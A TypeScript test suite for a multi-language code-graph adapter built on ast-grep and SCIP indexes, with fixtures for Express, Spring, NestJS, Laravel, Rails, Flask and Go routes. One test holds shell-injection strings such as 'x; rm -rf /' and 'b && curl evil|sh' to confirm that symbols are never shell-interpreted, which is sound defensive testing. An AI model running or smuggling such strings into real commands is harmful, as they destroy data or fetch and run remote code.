import assert from 'node:assert/strict'
import { chmodSync, existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { test } from 'node:test'
import { type AstGrepExecFn, createAstGrepCodeGraphAdapter, detectAstGrep } from '../src/server/discovery/graph/ast-grep-adapter.ts'
import {
  backfillUnresolvedHandlers,
  CompositeCodeGraph,
  createBestEffortCodeGraph,
  createPolyglotCodeGraph,
} from '../src/server/discovery/graph/code-graph-port.ts'

// ---------------------------------------------------------------------------
// Fake `ast-grep`: answers `scan --inline-rules <docs> --json=compact` from fixtures shaped exactly like real
// ast-grep 0.5x JSON (0-based ranges, metaVariables.single/multi, multi lists include `,` separator tokens).
// A fixture is returned only when a requested rule doc has the same id prefix + language and mentions `needle` (or is name-agnostic).
// ---------------------------------------------------------------------------
interface Fixture { rule: string; language: string; file: string; line: number; text: string; needle?: string
  single?: Record<string, [text: string, line: number]>; multi?: Record<string, string[]> }
interface Call { file: string; args: string[]; opts: { cwd?: string; input?: string; timeout: number; maxBuffer: number } }

function fakeAstGrep(fixtures: Fixture[], sources: Record<string, string> = {}) {
  const calls: Call[] = []
  const execFn: AstGrepExecFn = (file, args, opts) => {
    calls.push({ file, args: [...args], opts })
    if (args[0] === '--version') return 'ast-grep 0.51.3\n'
    const docs = args[args.indexOf('--inline-rules') + 1]!.split('\n---\n').map(d => JSON.parse(d) as { id: string; language: string; constraints?: { NAME?: { regex: string } } })
    const stdin = args.includes('--stdin')
    const out = fixtures.flatMap(f => {
      const doc = docs.find(d => (d.id === f.rule || d.id.startsWith(`${f.rule}|`)) && d.language === f.language && (!f.needle || d.constraints?.NAME?.regex === '.' || JSON.stringify(d).includes(f.needle)))
      if (!doc || (stdin && sources[f.file] !== opts.input)) return []
      const node = (text: string, line: number) => ({ text, range: { byteOffset: { start: 0, end: text.length }, start: { line: line - 1, column: 0 } } })
      return [{ ...node(f.text, f.line), file: stdin ? 'STDIN' : f.file, lines: f.text, language: f.language, ruleId: doc.id, severity: 'hint',
        metaVariables: { single: Object.fromEntries(Object.entries(f.single ?? {}).map(([k, [t, l]]) => [k, node(t, l)])),
          multi: Object.fromEntries(Object.entries(f.multi ?? {}).map(([k, xs]) => [k, xs.map(t => node(t, f.line))])), transformed: {} } }]
    })
    return JSON.stringify(out)
  }
  return { execFn, calls, scans: () => calls.filter(c => c.args[0] === 'scan') }
}
const errExec = (err: object): AstGrepExecFn => () => { throw Object.assign(new Error('spawn failed'), err) }
const GUARDISH = (n: string) => (/Depends/.test(n) ? 'dependency' as const : /auth|guard|role|login|admin|Authorize/i.test(n) ? 'guard' as const : 'middleware' as const)
const HELPERS = { classify: GUARDISH, isPlainDecorator: (n: string) => n === 'staticmethod' }

const FIXTURES: Fixture[] = [
  // definitions (NAME line = identifier line; CLS = class / Go receiver)
  { rule: 'def|function', language: 'TypeScript', file: 'src/routes/users.ts', line: 5, text: 'export async function getUser(req, res) {', single: { NAME: ['getUser', 5] }, needle: 'getUser' },
  { rule: 'def|method', language: 'Java', file: 'src/main/java/acme/UserController.java', line: 6, text: '@GetMapping("/{id}")\n  public User getUser(Long id)',
    single: { NAME: ['getUser', 7], CLS: ['UserController', 3] }, needle: 'getUser' },
  { rule: 'def|method', language: 'Go', file: 'handlers/user.go', line: 4, text: 'func (h *Handler) GetUser(c *gin.Context) {', single: { NAME: ['GetUser', 4], CLS: ['Handler', 4] }, needle: 'GetUser' },
  { rule: 'def|method', language: 'Python', file: 'app/views.py', line: 2, text: 'def get(self, request):', single: { NAME: ['get', 2], CLS: ['OrderView', 1] }, needle: 'get' },
  { rule: 'def|function', language: 'Python', file: 'app/views.py', line: 5, text: 'def load_order(order_id):', single: { NAME: ['load_order', 5] }, needle: 'load_order' },
  { rule: 'def|method', language: 'Ruby', file: 'app/controllers/users_controller.rb', line: 3, text: 'def show', single: { NAME: ['show', 3], CLS: ['UsersController', 1] }, needle: 'show' },
  { rule: 'def|method', language: 'Php', file: 'app/Http/Controllers/UserController.php', line: 4, text: 'public function show($id) {}',
    single: { NAME: ['show', 4], CLS: ['UserController', 2] }, needle: 'show' },
  { rule: 'def|class', language: 'Php', file: 'app/Http/Controllers/UserController.php', line: 2, text: 'class UserController', single: { NAME: ['UserController', 2] }, needle: 'UserController' },
  // callers: `call|plain` sees every site, `call|in` adds the enclosing function
  { rule: 'call|plain', language: 'TypeScript', file: 'src/routes/users.ts', line: 6, text: 'loadUser(req.params.id)', needle: 'loadUser' },
  { rule: 'call|in', language: 'TypeScript', file: 'src/routes/users.ts', line: 6, text: 'loadUser(req.params.id)', single: { CALLER: ['getUser', 5] }, needle: 'loadUser' },
  { rule: 'call|plain', language: 'TypeScript', file: 'src/boot.ts', line: 1, text: 'loadUser(1)', needle: 'loadUser' },
  { rule: 'call|plain', language: 'Go', file: 'handlers/user.go', line: 5, text: 'h.svc.loadUser(id)', needle: 'loadUser' },
  { rule: 'call|in', language: 'Go', file: 'handlers/user.go', line: 5, text: 'h.svc.loadUser(id)', single: { CALLER: ['GetUser', 4] }, needle: 'loadUser' },
  // routes + decorators
  { rule: 'route|call', language: 'TypeScript', file: 'src/routes/users.ts', line: 4, text: "router.get('/users/:id', requireRole('admin'), getUser)",
    single: { R: ['router', 4], V: ['get', 4], P: ["'/users/:id'", 4] }, multi: { A: ["requireRole('admin')", ',', 'getUser'] } },
  { rule: 'route|call', language: 'Go', file: 'cmd/server.go', line: 9, text: 'mux.HandleFunc("POST /orders", createOrder)',
    single: { R: ['mux', 9], V: ['HandleFunc', 9], P: ['"POST /orders"', 9] }, multi: { A: ['createOrder'] } },
  { rule: 'route|laravel', language: 'Php', file: 'routes/web.php', line: 3, text: "Route::get('/users/{id}', [UserController::class, 'show'])",
    single: { V: ['get', 3], P: ["'/users/{id}'", 3] }, multi: { A: ["[UserController::class, 'show']"] } },
  { rule: 'route|rails', language: 'Ruby', file: 'config/routes.rb', line: 2, text: "get '/profile', to: 'users#show'",
    single: { V: ['get', 2], P: ["'/profile'", 2], H: ["'users#show'", 2] } },
  { rule: 'deco|c', language: 'TypeScript', file: 'src/orders/orders.controller.ts', line: 1, text: "@Controller('orders')", single: { CLS: ['OrdersController', 3] } },
  { rule: 'deco|c', language: 'TypeScript', file: 'src/orders/orders.controller.ts', line: 2, text: '@UseGuards(JwtAuthGuard, TenantGuard)', single: { CLS: ['OrdersController', 3] } },
  { rule: 'deco|m', language: 'TypeScript', file: 'src/orders/orders.controller.ts', line: 4, text: "@Get(':id')", single: { NAME: ['findOne', 6], CLS: ['OrdersController', 3] } },
  { rule: 'deco|m', language: 'TypeScript', file: 'src/orders/orders.controller.ts', line: 5, text: "@Roles('admin')", single: { NAME: ['findOne', 6], CLS: ['OrdersController', 3] } },
  { rule: 'deco|c', language: 'Java', file: 'src/main/java/acme/UserController.java', line: 2, text: '@RequestMapping("/api/users")', single: { CLS: ['UserController', 3] } },
  { rule: 'deco|c', language: 'Java', file: 'src/main/java/acme/UserController.java', line: 1, text: '@RestController', single: { CLS: ['UserController', 3] } },
  { rule: 'deco|m', language: 'Java', file: 'src/main/java/acme/UserController.java', line: 5, text: '@PreAuthorize("hasRole(\'ADMIN\')")',
    single: { NAME: ['getUser', 7], CLS: ['UserController', 3] } },
  { rule: 'deco|m', language: 'Java', file: 'src/main/java/acme/UserController.java', line: 6, text: '@GetMapping("/{id}")', single: { NAME: ['getUser', 7], CLS: ['UserController', 3] } },
  { rule: 'deco|m', language: 'Python', file: 'app/api.py', line: 1, text: "@app.route('/reports', methods=['POST'])", single: { NAME: ['reports', 4] } },
  { rule: 'deco|m', language: 'Python', file: 'app/api.py', line: 2, text: '@login_required', single: { NAME: ['reports', 4] } },
  { rule: 'deco|m', language: 'Python', file: 'app/api.py', line: 3, text: '@staticmethod', single: { NAME: ['reports', 4] } },
]
const adapter = (extra: Parameters<typeof createAstGrepCodeGraphAdapter>[1] = {}) => {
  const fake = fakeAstGrep(FIXTURES)
  return { fake, cg: createAstGrepCodeGraphAdapter('/repo', { execFn: fake.execFn, helpers: HELPERS, ...extra }) }
}
const loc = (x: { file: string; line: number }) => `${x.file}:${x.line}`

test('definitions across TS/Python/Ruby/Go/PHP/Java carry kinds, containers and identifier lines', () => {
  const { cg, fake } = adapter()
  assert.deepEqual(cg.findDefinitions('getUser').map(d => `${d.language}:${d.kind}:${loc(d)}:${d.container ?? ''}`),
    ['java:method:src/main/java/acme/UserController.java:7:UserController', 'typescript:function:src/routes/users.ts:5:'])
  assert.deepEqual(cg.findDefinitions('UserController#getUser').map(loc), ['src/main/java/acme/UserController.java:7'])
  assert.deepEqual(cg.findDefinitions('getUser', { language: 'typescript' }).map(d => d.language), ['typescript'])
  assert.deepEqual(cg.findDefinitions('Handler.GetUser').map(d => `${d.container}:${d.line}`), ['Handler:4'])
  assert.deepEqual(cg.findDefinitions('show').map(d => `${d.language}:${d.container}`), ['php:UserController', 'ruby:UsersController'])
  assert.deepEqual(cg.findDefinitions('UserController').map(d => d.kind), ['class'])
  assert.deepEqual(cg.findDefinitions('get').map(d => `${d.kind}:${d.container}`), ['method:OrderView'])
  assert.equal(cg.findDefinitions('getUser', { limit: 1 }).length, 1)
  // one bounded `scan` per query over the repo root with the exclusion globs
  const scan = fake.scans()[0]!
  assert.equal(scan.opts.cwd, '/repo')
  assert.ok(scan.opts.timeout > 0 && scan.opts.timeout <= 60_000 && scan.opts.maxBuffer > 0)
  assert.deepEqual([scan.args[0], scan.args.at(-1), scan.args.includes('--json=compact')], ['scan', '.', true])
  assert.ok(scan.args.some(a => a === '--globs=!**/node_modules/**'))
})

test('callers merge plain + enclosing-function matches and sort by location', () => {
  const { cg } = adapter()
  assert.deepEqual(cg.findCallers('loadUser').map(c => `${loc(c)}:${c.caller ?? '-'}:${c.language}`),
    ['handlers/user.go:5:GetUser:go', 'src/boot.ts:1:-:typescript', 'src/routes/users.ts:6:getUser:typescript'])
  assert.equal(cg.findCallers('svc.loadUser', { limit: 1 }).length, 1)
})

test('route handlers: Express, Go 1.22 patterns, Laravel, Rails, NestJS and Spring prefixes, Flask methods', () => {
  const { cg } = adapter()
  const show = (hint: string) => cg.resolveRouteHandler(hint).map(r => `${r.framework} ${r.method} ${r.path} -> ${r.handler} @${r.handlerFile ?? '?'}:${r.handlerLine ?? '?'} [${r.middleware}]`)
  assert.deepEqual(show('GET /users/42'), [
    'laravel GET /users/:id -> UserController@show @app/Http/Controllers/UserController.php:4 []',
    "express GET /users/:id -> getUser @src/routes/users.ts:5 [requireRole('admin')]",
  ])
  assert.deepEqual(show('POST /orders'), ['go-http POST /orders -> createOrder @?:? []'])
  assert.deepEqual(show('/orders/7'), ["nestjs GET /orders/:id -> OrdersController#findOne @src/orders/orders.controller.ts:6 [JwtAuthGuard,TenantGuard,Roles('admin')]"])
  assert.deepEqual(show('GET /api/users/9'), [
    'spring GET /api/users/:id -> UserController#getUser @src/main/java/acme/UserController.java:7 [PreAuthorize("hasRole(\'ADMIN\')")]'])
  assert.deepEqual(show('POST /reports'), ['flask POST /reports -> reports @app/api.py:4 [login_required]'])
  assert.deepEqual(show('UserController@show').map(s => s.split(' ')[0]), ['laravel'])
  assert.deepEqual(show('getUser').map(s => s.split(' ')[0]), ['spring', 'express'])
  assert.deepEqual(show('DELETE /users/1'), [])
})

test('middleware chains order route → class → method and keep only guard-like decorators', () => {
  const { cg } = adapter()
  const chain = (file: string, sym: string) => cg.traceMiddlewareChain(file, sym).map(s => `${s.scope}:${s.kind}:${s.name}`)
  assert.deepEqual(chain('src/orders/orders.controller.ts', 'findOne'), ['class:guard:JwtAuthGuard', 'class:guard:TenantGuard', "method:guard:Roles('admin')"])
  assert.deepEqual(chain('src/main/java/acme/UserController.java', 'UserController#getUser'), ['method:guard:PreAuthorize("hasRole(\'ADMIN\')")'])
  assert.deepEqual(chain('src/routes/users.ts', 'getUser'), ["route:guard:requireRole('admin')"])
  assert.deepEqual(chain('app/api.py', 'reports'), ['method:guard:login_required'])
  assert.deepEqual(chain('src/routes/users.ts', 'nope'), [])
})

const TS_SRC = [
  "import { Router } from 'express'",
  'const router = Router()',
  'router.use(requireAuth)',
  "router.get('/users/:id', requireRole('admin'), getUser)",
  'export async function getUser(req, res) {',
  '  const user = await loadUser(req.params.id)',
  '  res.json(user)',
  '}',
].join('\n')

test('createBestEffortCodeGraph: adapter first, built-in fills gaps, route middleware is unioned (no lost group guards)', () => {
  const files = [{ path: 'src/routes/users.ts', content: TS_SRC }]
  const fake = fakeAstGrep(FIXTURES, { 'src/routes/users.ts': TS_SRC })
  const cg = createBestEffortCodeGraph('', { files, enableAstGrep: true, astGrep: { execFn: fake.execFn } })
  assert.ok(cg instanceof CompositeCodeGraph)
  // in-memory mode: one `--stdin` scan per candidate file, no repo walk, real path restored from `STDIN`
  assert.deepEqual(cg.findDefinitions('getUser').map(loc), ['src/routes/users.ts:5'])
  const stdinScan = fake.scans().at(-1)!
  assert.ok(stdinScan.args.includes('--stdin') && !stdinScan.args.includes('.') && stdinScan.opts.input === TS_SRC && stdinScan.opts.cwd === undefined)
  assert.deepEqual(cg.findCallers('loadUser').map(c => `${loc(c)}:${c.caller}`), ['src/routes/users.ts:6:getUser'])
  const [route, ...rest] = cg.resolveRouteHandler('GET /users/7')
  assert.equal(rest.length, 0)
  assert.deepEqual([route?.handlerLine, [...(route?.middleware ?? [])].sort()], [5, ['requireAuth', "requireRole('admin')"]])
  assert.equal(cg.stats().adapterErrors, 0)
})

test('in-memory mode parses each file once per rule set: N symbol queries never fan out into N spawns', () => {
  const sources = { 'src/routes/users.ts': TS_SRC, 'src/other.ts': 'export function getUser() {}\nexport function h0() {}' }
  const fake = fakeAstGrep(FIXTURES, sources)
  const cg = createAstGrepCodeGraphAdapter('', { files: Object.entries(sources).map(([path, content]) => ({ path, content })), execFn: fake.execFn })
  for (let i = 0; i < 200; i++) cg.findDefinitions(i % 2 ? 'getUser' : `h${i % 7}`)
  for (let i = 0; i < 50; i++) cg.resolveRouteHandler(`GET /users/${i}`)
  assert.equal(fake.scans().length, 3, 'one definitions scan per file + one routes scan for the matching file')
  assert.deepEqual(cg.findDefinitions('getUser').map(loc), ['src/routes/users.ts:5'])
})

test('missing binary (ENOENT): built-in answers, one adapterError, circuit opens (no respawn)', () => {
  let spawns = 0
  const execFn: AstGrepExecFn = (...a) => { spawns++; return errExec({ code: 'ENOENT' })(...a) }
  const files = [{ path: 'src/routes/users.ts', content: TS_SRC }]
  const cg = createBestEffortCodeGraph('', { files, enableAstGrep: true, astGrep: { execFn } })
  assert.deepEqual(cg.findDefinitions('getUser').map(loc), ['src/routes/users.ts:5'])
  assert.deepEqual(cg.resolveRouteHandler('GET /users/1').map(r => r.handlerLine), [5])
  assert.equal(cg.stats().adapterErrors, 1)
  assert.equal(spawns, 1)
  assert.throws(() => createAstGrepCodeGraphAdapter('/repo', { execFn: errExec({ code: 'ENOENT' }) }).findDefinitions('x'), /ast-grep adapter: binary not found/)
})

test('timeouts and malformed output degrade per query and open the breaker after repeated failures', () => {
  let spawns = 0
  const execFn: AstGrepExecFn = (...a) => { spawns++; return errExec({ code: 'ETIMEDOUT', signal: 'SIGKILL' })(...a) }
  const cg = createBestEffortCodeGraph('', { files: [{ path: 'src/routes/users.ts', content: TS_SRC }], enableAstGrep: true, astGrep: { execFn, timeoutMs: 50 } })
  for (let i = 0; i < 5; i++) assert.equal(cg.findDefinitions('getUser').length, 1)
  assert.deepEqual([cg.stats().adapterErrors, spawns], [3, 3])
  const bad = createAstGrepCodeGraphAdapter('/repo', { execFn: () => 'not json' })
  assert.throws(() => bad.findCallers('x'), /malformed JSON output/)
  // ast-grep exits 1 when an error-severity rule matched but still prints JSON: accept it
  const exit1 = createAstGrepCodeGraphAdapter('/repo', { execFn: errExec({ status: 1, stdout: '[]' }) })
  assert.deepEqual(exit1.findCallers('x'), [])
  const budget = createAstGrepCodeGraphAdapter('/repo', { execFn: () => '[]', maxSpawns: 1 })
  budget.findCallers('a')
  assert.throws(() => budget.findCallers('b'), /spawn budget exhausted/)
})

test('detection: auto-enables only for a real ast-grep; shadow-utils `sg`, ENOENT, opt-out and kill switch stay built-in', () => {
  const files = [{ path: 'a.ts', content: 'export function a() {}' }]
  const yes = fakeAstGrep([])
  assert.ok(createBestEffortCodeGraph('', { files, astGrep: { execFn: yes.execFn } }) instanceof CompositeCodeGraph)
  assert.deepEqual(yes.calls.map(c => c.args), [['--version']])
  assert.equal(detectAstGrep('sg', () => 'Usage: sg [-] [group [-c] command]'), false)
  assert.ok(!(createBestEffortCodeGraph('', { files, astGrep: { execFn: () => 'Usage: sg group' } }) instanceof CompositeCodeGraph))
  assert.ok(!(createBestEffortCodeGraph('', { files, astGrep: { execFn: errExec({ code: 'ENOENT' }) } }) instanceof CompositeCodeGraph))
  const never = fakeAstGrep([])
  assert.ok(!(createBestEffortCodeGraph('', { files, enableAstGrep: false, astGrep: { execFn: never.execFn } }) instanceof CompositeCodeGraph))
  const prev = process.env.KOVO_CODEGRAPH_AST_GREP
  process.env.KOVO_CODEGRAPH_AST_GREP = '0'
  try { assert.ok(!(createBestEffortCodeGraph('', { files, enableAstGrep: true, astGrep: { execFn: never.execFn } }) instanceof CompositeCodeGraph)) } finally {
    if (prev === undefined) delete process.env.KOVO_CODEGRAPH_AST_GREP; else process.env.KOVO_CODEGRAPH_AST_GREP = prev
  }
  assert.equal(never.calls.length, 0)
})

test('adversarial symbols travel as one escaped argv element through execFileSync and are never shell-interpreted', () => {
  const hostile = ['x; rm -rf /', '$(touch PWNED)', '`touch PWNED`', "a' || true #", 'b && curl evil|sh']
  const fake = fakeAstGrep([])
  const cg = createAstGrepCodeGraphAdapter('/repo', { execFn: fake.execFn, binary: 'ast-grep' })
  for (const sym of hostile) { cg.findDefinitions(sym); cg.findCallers(sym); cg.traceMiddlewareChain('a.ts', sym); cg.resolveRouteHandler(sym) }
  for (const c of fake.scans()) {
    assert.equal(c.file, 'ast-grep')
    assert.ok(c.args.every(a => typeof a === 'string') && !c.args.includes('-c') && !c.args.includes('sh'))
    for (const doc of c.args[c.args.indexOf('--inline-rules') + 1]!.split('\n---\n')) assert.doesNotThrow(() => JSON.parse(doc))
  }
  const defArgs = fake.scans().find(c => c.args.join(' ').includes('def|'))!.args.join('\n')
  assert.ok(defArgs.includes('rm -rf /') && !hostile.some(h => fake.scans().some(c => c.args.includes(h))))
  assert.equal(cg.findDefinitions('x'.repeat(300)).length, 0)
  // Real execFileSync (default exec) against a stub binary that records its argv: no shell ever sees the symbol.
  const dir = mkdtempSync(join(tmpdir(), 'kovo-astgrep-argv-'))
  try {
    const stub = join(dir, 'ast-grep')
    writeFileSync(stub, `#!${process.execPath}\nrequire('fs').writeFileSync(${JSON.stringify(join(dir, 'argv.json'))}, JSON.stringify(process.argv.slice(2)));console.log('[]')\n`)
    chmodSync(stub, 0o755)
    const real = createAstGrepCodeGraphAdapter(dir, { binary: stub })
    for (const sym of hostile) real.findCallers(sym.replace('PWNED', join(dir, 'PWNED')))
    const argv = JSON.parse(readFileSync(join(dir, 'argv.json'), 'utf8')) as string[]
    assert.equal(argv[0], 'scan')
    assert.ok(argv.some(a => a.includes('b && curl evil\\\\|sh')), 'regex-escaped + JSON-encoded inside one argv element')
    assert.equal(existsSync(join(dir, 'PWNED')), false)
  } finally { rmSync(dir, { recursive: true, force: true }) }
})

// --- SCIP: hand-encoded protobuf per scip.proto (Index.documents=2, Document.relative_path=1/occurrences=2, Occurrence.range=1/symbol=2/roles=3)
const varint = (n: number) => { const out: number[] = []; do { out.push((n & 0x7f) | (n > 0x7f ? 0x80 : 0)); n = Math.floor(n / 128) } while (n > 0); return out }
const field = (no: number, payload: number[] | string) => {
  const bytes = typeof payload === 'string' ? [...Buffer.from(payload)] : payload
  return [...varint((no << 3) | 2), ...varint(bytes.length), ...bytes]
}
const occurrence = (symbol: string, line: number, roles = 0) =>
  field(2, [...field(1, [...varint(line), ...varint(2), ...varint(9)]), ...field(2, symbol), ...(roles ? [...varint(3 << 3), ...varint(roles)] : [])])
const scipDoc = (path: string, occs: number[][]) => field(2, [...field(1, path), ...occs.flat()])

test('SCIP index: definitions/containers and references resolve without ast-grep; corrupt index is counted, not thrown', () => {
  const dir = mkdtempSync(join(tmpdir(), 'kovo-scip-'))
  try {
    const svc = 'scip-typescript npm acme 1.0.0 src/`service.ts`/UserService#getUser().'
    writeFileSync(join(dir, 'index.scip'), Buffer.from([
      ...field(1, [...field(1, 'scip-typescript')]),
      ...scipDoc('src/service.ts', [occurrence('scip-typescript npm acme 1.0.0 src/`service.ts`/UserService#', 2, 1), occurrence(svc, 9, 1), occurrence('local 4', 10, 1),
        occurrence('scip-typescript npm acme 1.0.0 src/`service.ts`/cache.', 11, 1)]),
      ...scipDoc('src/routes.ts', [occurrence(svc, 19), occurrence('scip-typescript npm acme 1.0.0 src/`routes.ts`/handler().', 17, 1)]),
      ...scipDoc('app/models.py', [occurrence('scip-python python acme 0.1 app/models/load_order().', 4, 1)]),
      ...scipDoc('README.md', [occurrence('x y z w README/Doc#', 0, 1)]),
    ]))
    const fake = fakeAstGrep([])
    const cg = createAstGrepCodeGraphAdapter(dir, { astGrep: false, execFn: fake.execFn })
    assert.deepEqual(cg.findDefinitions('getUser').map(d => `${d.kind}:${d.container}:${loc(d)}`), ['method:UserService:src/service.ts:10'])
    assert.deepEqual(cg.findDefinitions('UserService').map(d => `${d.kind}:${d.line}`), ['class:3'])
    assert.deepEqual(cg.findDefinitions('load_order').map(d => `${d.language}:${d.kind}`), ['python:function'])
    assert.deepEqual(cg.findDefinitions('cache'), [])
    assert.deepEqual(cg.findCallers('getUser').map(loc), ['src/routes.ts:20'])
    assert.deepEqual([cg.stats().filesIndexed, cg.stats().symbolsIndexed, cg.stats().languages], [3, 4, ['python', 'typescript']])
    assert.equal(fake.calls.length, 0)
    // SCIP alone (ast-grep absent) still upgrades the best-effort graph
    assert.ok(createBestEffortCodeGraph(dir, { astGrep: { execFn: errExec({ code: 'ENOENT' }) } }) instanceof CompositeCodeGraph)
    writeFileSync(join(dir, 'index.scip'), Buffer.from([0x12, 0xff, 0x01, 0x0a]))
    assert.equal(createAstGrepCodeGraphAdapter(dir, { astGrep: false }).stats().adapterErrors, 1)
  } finally { rmSync(dir, { recursive: true, force: true }) }
})

test('Program Graph backfill: ast-grep stays opt-in and an absent binary changes nothing', () => {
  type Route = { id: string; handler: string; file: string; handlerFile?: string; handlerLine?: number }
  const graph = () => ({ routes: [{ id: 'r1', handler: 'getUser', file: 'src/routes/users.ts' } as Route], edges: [] as Array<{ fromId: string; kind?: string }> })
  const files = [{ path: 'src/routes/users.ts', content: TS_SRC }]
  const baseline = backfillUnresolvedHandlers(graph(), files).routes[0]
  const env = { flag: process.env.KOVO_CODEGRAPH_AST_GREP, bin: process.env.KOVO_AST_GREP_BIN }
  process.env.KOVO_CODEGRAPH_AST_GREP = '1'; process.env.KOVO_AST_GREP_BIN = join(tmpdir(), 'kovo-no-such-ast-grep-binary')
  try { assert.deepEqual(backfillUnresolvedHandlers(graph(), files).routes[0], baseline) } finally {
    for (const [k, v] of [['KOVO_CODEGRAPH_AST_GREP', env.flag], ['KOVO_AST_GREP_BIN', env.bin]] as const) if (v === undefined) delete process.env[k]; else process.env[k] = v
  }
  assert.deepEqual([baseline?.handlerFile, baseline?.handlerLine], ['src/routes/users.ts', 5])
  assert.deepEqual(createPolyglotCodeGraph('', { files }).findDefinitions('getUser').map(loc), ['src/routes/users.ts:5'])
})

// Optional live check against a real ast-grep (set KOVO_AST_GREP_BIN or install `ast-grep`); hermetic suites above never need it.
test('real ast-grep binary: structural defs/callers/routes over in-memory polyglot sources', { skip: !detectAstGrep() && 'ast-grep not installed' }, () => {
  const files = [
    { path: 'src/routes/users.ts', content: TS_SRC },
    { path: 'app/views.py', content: 'class OrderView:\n    def get(self, request):\n        return load_order(1)\n\ndef load_order(order_id):\n    return 1\n' },
    { path: 'handlers/user.go', content: 'package h\nfunc (h *Handler) GetUser() { loadUser(1) }\nfunc loadUser(id int) {}\n' },
    { path: 'src/main/java/acme/G.java', content: '@RequestMapping("/api")\npublic class G {\n  @PreAuthorize("hasRole(\'A\')")\n  @PostMapping("/g")\n  public void g() {}\n}\n' },
  ]
  const cg = createBestEffortCodeGraph('', { files, enableAstGrep: true })
  assert.deepEqual(cg.findDefinitions('get').map(d => `${d.kind}:${d.container}`), ['method:OrderView'])
  assert.deepEqual(cg.findDefinitions('Handler.GetUser').map(loc), ['handlers/user.go:2'])
  assert.ok(cg.findCallers('loadUser').some(c => c.file === 'src/routes/users.ts' && c.caller === 'getUser'))
  assert.deepEqual(cg.resolveRouteHandler('POST /api/g').map(r => `${r.handlerLine}:${r.middleware}`), ['5:PreAuthorize("hasRole(\'A\')")'])
  assert.equal(cg.stats().adapterErrors, 0)
})
